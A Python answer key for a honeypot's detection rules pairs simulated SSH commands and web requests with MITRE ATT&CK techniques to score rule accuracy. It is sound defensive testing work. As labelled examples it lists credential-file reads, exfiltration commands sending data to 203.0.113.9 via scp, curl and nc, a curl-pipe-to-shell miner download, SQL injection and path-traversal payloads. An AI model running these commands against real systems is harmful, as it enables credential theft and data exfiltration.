"""The hand-labelled answer key for the rules.

Each item is one event plus the label a human analyst would give it: a MITRE
technique and a goal, or (None, "none") when no rule should fire. The key was
written by hand from the attacker's point of view, not from the rules.

The plan checks the rules with a key like this (precision, recall and a confusion
matrix per goal). `uv run python -m observability.rules_report` prints those.

Items marked GAP are commands an analyst would label but the rules do not cover
yet. They stay in the key on purpose, so the numbers are honest.
"""

from dataclasses import dataclass

from common.events import Door, Event, EventType

NONE = "none"  # the "goal" of an event that no rule should label


@dataclass(frozen=True)
class KeyItem:
    event: Event
    technique: str | None
    goal: str
    gap: bool = False


def ssh(command: str) -> Event:
    return Event(
        door=Door.SSH, type=EventType.SSH_COMMAND, payload={"command": command}
    )


def web(path: str, query: str | None = None, status: int = 200) -> Event:
    payload = {"method": "GET", "path": path, "status_code": status}
    if query:
        payload["query"] = query
    return Event(door=Door.WEB, type=EventType.WEB_REQUEST, payload=payload)


def post(body: str) -> Event:
    return Event(
        door=Door.WEB,
        type=EventType.WEB_POST_BODY,
        payload={"path": "/login", "body": body},
    )


def failed_ssh(user: str = "admin") -> Event:
    return Event(
        door=Door.SSH,
        type=EventType.SSH_AUTH_ATTEMPT,
        payload={"username": user, "allowed": False, "reason": "invalid_credentials"},
    )


def failed_web_login() -> Event:
    return Event(
        door=Door.WEB,
        type=EventType.WEB_REQUEST,
        payload={"method": "POST", "path": "/login", "status_code": 401},
    )


CRED, REC, DATA, UNK = "credential_hunting", "reconnaissance", "data_theft", "unknown"

# fmt: off
KEY: tuple[KeyItem, ...] = (
    # ---------------------------------------------------- SSH: credential hunting
    KeyItem(ssh("cat ~/.aws/credentials"), "T1552.001", CRED),
    KeyItem(ssh("cat .env"), "T1552.001", CRED),
    KeyItem(ssh("cat /srv/app/.env.production"), "T1552.001", CRED),
    KeyItem(ssh("ls ~/.ssh"), "T1552.004", CRED),
    KeyItem(ssh("cat ~/.ssh/id_rsa"), "T1552.004", CRED),
    KeyItem(ssh("find / -name id_rsa 2>/dev/null"), "T1552.004", CRED),
    KeyItem(ssh("find / -name '*.pem' 2>/dev/null"), "T1552.004", CRED),
    KeyItem(ssh("cat /etc/shadow"), "T1003.008", CRED),
    KeyItem(ssh("sudo cat /etc/shadow"), "T1003.008", CRED),
    KeyItem(ssh("cat ~/.bash_history"), "T1552.003", CRED),
    KeyItem(ssh("history"), "T1552.003", CRED),
    KeyItem(ssh("grep -ri password /var/www"), "T1552.001", CRED),
    KeyItem(ssh('find / -name "*password*" 2>/dev/null'), "T1552.001", CRED),
    KeyItem(ssh("cat /var/www/html/wp-config.php"), "T1552.001", CRED),
    KeyItem(ssh("cat ~/.pgpass"), "T1552.001", CRED),
    KeyItem(ssh("cat ~/.git-credentials"), "T1552.001", CRED),
    KeyItem(ssh("cat ~/.docker/config.json"), "T1552.001", CRED),
    # ---------------------------------------------------- SSH: reconnaissance
    KeyItem(ssh("whoami"), "T1033", REC),
    KeyItem(ssh("id"), "T1033", REC),
    KeyItem(ssh("last"), "T1033", REC),
    KeyItem(ssh("whoami; id; uname -a"), "T1033", REC),
    KeyItem(ssh("uname -a"), "T1082", REC),
    KeyItem(ssh("cat /etc/os-release"), "T1082", REC),
    KeyItem(ssh("lscpu"), "T1082", REC),
    KeyItem(ssh("env"), "T1082", REC),
    KeyItem(ssh("ls"), "T1083", REC),
    KeyItem(ssh("ls -la /opt"), "T1083", REC),
    KeyItem(ssh("pwd"), "T1083", REC),
    KeyItem(ssh("cd /var/www && ls"), "T1083", REC),
    KeyItem(ssh("ps aux"), "T1057", REC),
    KeyItem(ssh("ifconfig"), "T1016", REC),
    KeyItem(ssh("ip a"), "T1016", REC),
    KeyItem(ssh("netstat -tulpn"), "T1049", REC),
    KeyItem(ssh("ss -tulpn"), "T1049", REC),
    KeyItem(ssh("cat /etc/passwd"), "T1087.001", REC),
    KeyItem(ssh("dpkg -l"), "T1518", REC),
    KeyItem(ssh("systemctl list-units"), "T1007", REC),
    KeyItem(ssh("docker ps"), "T1613", REC, gap=True),
    KeyItem(ssh("ping -c 1 10.77.0.1"), "T1018", REC, gap=True),
    KeyItem(ssh("nslookup db.internal"), "T1018", REC, gap=True),
    # ---------------------------------------------------- SSH: data theft
    KeyItem(ssh("mysqldump -u root customers > /tmp/c.sql"), "T1005", DATA),
    KeyItem(ssh("sqlite3 /srv/app/portal.db .dump"), "T1005", DATA),
    KeyItem(ssh('sqlite3 portal.db "select * from customers"'), "T1005", DATA),
    KeyItem(ssh("tar czf /tmp/backup.tgz /var/www"), "T1560.001", DATA),
    KeyItem(ssh("zip -r /tmp/data.zip /home/deploy"), "T1560.001", DATA),
    KeyItem(ssh("scp /tmp/data.tgz attacker@203.0.113.9:/tmp/"), "T1048", DATA),
    KeyItem(ssh("curl -T /tmp/data.tgz http://203.0.113.9/up"), "T1048", DATA),
    KeyItem(ssh("nc 203.0.113.9 4444 < /etc/passwd"), "T1048", DATA),
    KeyItem(ssh("cat /var/backups/db.sql.gz"), "T1005", DATA),
    KeyItem(ssh("ls /var/backups"), "T1005", DATA),
    KeyItem(ssh("head -n 20 /opt/backups/customers.csv"), "T1005", DATA),
    KeyItem(ssh("cat /home/finance/payroll_2026.xlsx"), "T1005", DATA),
    KeyItem(ssh("curl -u admin:Spring2026 localhost/admin"), "T1078", DATA),
    # ---------------------------------------------------- SSH: other behaviour
    KeyItem(ssh("wget http://203.0.113.9/x.sh"), "T1105", UNK),
    KeyItem(ssh("curl -s http://203.0.113.9/miner | sh"), "T1105", UNK),
    # ---------------------------------------------------- SSH: nothing to label
    KeyItem(ssh("echo hello"), None, NONE),
    KeyItem(ssh("clear"), None, NONE),
    KeyItem(ssh("exit"), None, NONE),
    KeyItem(ssh("cd /tmp"), None, NONE),
    KeyItem(ssh("date"), None, NONE),
    KeyItem(ssh("man ls"), None, NONE),
    KeyItem(ssh("touch /tmp/x"), None, NONE),
    KeyItem(ssh("vim notes.txt"), None, NONE),
    KeyItem(ssh("sleep 5"), None, NONE),
    # ---------------------------------------------------- Web: credential hunting
    KeyItem(web("/.env"), "T1552.001", CRED),
    KeyItem(web("/.git/config"), "T1552.001", CRED),
    KeyItem(web("/.htpasswd"), "T1552.001", CRED),
    KeyItem(web("/wp-config.php.bak"), "T1552.001", CRED),
    KeyItem(web("/.aws/credentials"), "T1552.001", CRED),
    KeyItem(web("/id_rsa"), "T1552.004", CRED),
    # ---------------------------------------------------- Web: data theft
    KeyItem(web("/customers", "q=' OR '1'='1"), "T1190", DATA),
    KeyItem(web("/customers", "q=' OR 1=1--"), "T1190", DATA),
    KeyItem(web("/customers", "q=x' UNION SELECT username,password FROM users--"), "T1190", DATA),
    KeyItem(web("/customers", "q=%27%20UNION%20SELECT%201,2--"), "T1190", DATA),
    KeyItem(web("/customers", "q=1; SELECT sleep(5)--"), "T1190", DATA),
    KeyItem(web("/../../etc/passwd"), "T1190", DATA),
    KeyItem(web("/static/..%2f..%2fetc%2fpasswd"), "T1190", DATA),
    KeyItem(post("username=admin&password=' OR '1'='1"), "T1190", DATA),
    KeyItem(web("/customers", "q=smith"), "T1213", DATA),
    KeyItem(web("/orders/1042"), "T1213", DATA),
    KeyItem(web("/reports/export"), "T1213", DATA),
    KeyItem(web("/backup.sql"), "T1005", DATA),
    KeyItem(web("/uploads/db_dump.zip"), "T1005", DATA),
    # ---------------------------------------------------- Web: reconnaissance
    KeyItem(web("/admin"), "T1083", REC),
    KeyItem(web("/wp-admin"), "T1083", REC),
    KeyItem(web("/robots.txt"), "T1083", REC),
    KeyItem(web("/phpmyadmin/"), "T1083", REC),
    # ---------------------------------------------------- Failed logins
    KeyItem(failed_ssh("admin"), "T1110.001", UNK),
    KeyItem(failed_ssh("root"), "T1110.001", UNK),
    KeyItem(failed_web_login(), "T1110.001", UNK),
    # ---------------------------------------------------- Web: nothing to label
    KeyItem(web("/"), None, NONE),
    KeyItem(web("/login"), None, NONE),
    KeyItem(web("/favicon.ico"), None, NONE),
    KeyItem(web("/static/app.css"), None, NONE),
    KeyItem(post("username=admin&password=admin123"), None, NONE),
)
# fmt: on
